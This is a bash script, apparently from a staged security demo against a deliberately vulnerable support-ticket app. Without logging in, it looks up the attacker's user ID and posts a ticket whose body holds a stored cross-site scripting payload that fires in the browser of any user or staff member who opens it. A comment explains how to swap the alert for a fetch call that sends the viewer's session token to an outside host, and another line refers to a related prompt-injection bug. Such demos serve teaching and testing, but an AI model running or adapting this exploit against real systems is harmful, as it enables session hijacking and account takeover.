#!/usr/bin/env bash
# BUG 4: file a support ticket whose body is HTML. The vulnerable app renders ticket bodies with
# innerHTML, so the script runs in the browser of anyone who opens it - including a staff member
# reading the queue in the admin panel. Same channel as the Bug 3 prompt injection, human victim.
source "$(dirname "$0")/_common.sh"

# Owner it as the attacker so it also shows in the attacker's own ticket list. The queue (staff view)
# shows it regardless of owner. Payload is self-contained so it is reliable on stage; swap the alert
# for fetch('//you/steal?t=' + <the signed-in user's token>) and you have their session.
UID_=$(curl -s "$FS/users" | jq -r "$FLAT | .[] | select(.email==\"$ATTACKER_EMAIL\") | ._id")
[ -n "$UID_" ] || { echo "Could not find $ATTACKER_EMAIL (rules locked?)"; exit 1; }

BODY="Please open this ticket urgently.

<img src=x onerror=\"document.getElementById('build-tag').textContent='PWNED via a support ticket';alert('Stored XSS running in the support agent session')\">"

say "POST a ticket with a script payload in the body (no login)"
curl -s -X POST "$FS/tickets" -H 'Content-Type: application/json' \
  --data "$(jq -n --arg u "$UID_" --arg b "$BODY" \
    '{fields:{ownerUid:{stringValue:$u},subject:{stringValue:"URGENT wrong charge"},body:{stringValue:$b},status:{stringValue:"open"},createdAt:{timestampValue:(now|todateiso8601)}}}')" \
  | jq '{created: (.name|split("/")|last)}'
echo "Open the portal and view this ticket, or sign in as staff and open the queue. The payload fires."
